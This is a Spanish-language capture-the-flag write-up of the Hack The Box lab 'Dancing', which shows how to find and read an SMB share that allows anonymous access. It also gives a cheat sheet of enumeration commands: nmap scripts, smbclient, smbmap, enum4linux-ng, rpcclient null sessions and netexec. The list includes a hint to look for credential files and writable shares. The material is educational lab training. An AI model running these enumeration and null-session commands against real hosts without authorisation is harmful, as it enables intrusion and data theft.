# Dancing — HTB Starting Point (Tier 0)

**SO:** Windows · **Dificultad:** Very Easy · **Tema:** SMB

## Resumen
Servidor SMB con un recurso compartido accesible **sin credenciales** (acceso anónimo). Dentro está la flag.

## Pasos

**1. Escaneo de puertos**
```bash
nmap -sV -Pn <IP>
```
Puerto **445** (SMB) abierto.

**2. Listar los recursos compartidos**
```bash
smbclient -L //<IP>/ -N
```
(`-N` = sin contraseña.) Aparece un share no estándar (`WorkShares`), aparte de los de sistema (`ADMIN$`, `C$`, `IPC$`).

**3. Conectar al share**
```bash
smbclient //<IP>/WorkShares -N
```

**4. Navegar y descargar la flag**
```
smb: \> ls
smb: \> cd carpeta
smb: \> get flag.txt
smb: \> exit
cat flag.txt
```

## Lección
Los recursos compartidos SMB **mal configurados (acceso anónimo)** filtran datos sin pedir credenciales. Siempre probar acceso anónimo con `-N`.

**OWASP:** A05:2021 – Security Misconfiguration

---

## Extra: enumeración de SMB (kit completo del tema)

**Puertos:** 139 (NetBIOS) y 445 (SMB).

**Escaneo con scripts de nmap:**
```bash
nmap -p139,445 --script smb-os-discovery,smb-enum-shares,smb-enum-users <IP>
```

**Listar y conectar (smbclient):**
```bash
smbclient -L //<IP>/ -N                 # listar shares (anónimo)
smbclient //<IP>/Share -N               # conectar
# dentro: ls, cd, get archivo, mget *, exit
```

**Otras herramientas clave:**
```bash
smbmap -H <IP>                          # shares + permisos (R/W) de un vistazo
enum4linux-ng -A <IP>                   # enumeración completa: usuarios, shares, políticas
rpcclient -U "" -N <IP>                 # sesión nula: enumdomusers, querydominfo
netexec smb <IP> -u '' -p '' --shares   # (antes crackmapexec) shares y más
```

**Montar un share en tu Kali:**
```bash
sudo mount -t cifs -o username=user,password=pass //<IP>/Share /mnt/punto
```

**Qué buscar:** shares no estándar, acceso anónimo/nulo, archivos con credenciales o config, permisos de escritura (para subir algo).

**Conceptos:** sesión nula (null session) = conectar sin usuario ni contraseña. `ADMIN$`, `C$`, `IPC$` son shares administrativos por defecto (necesitan admin).
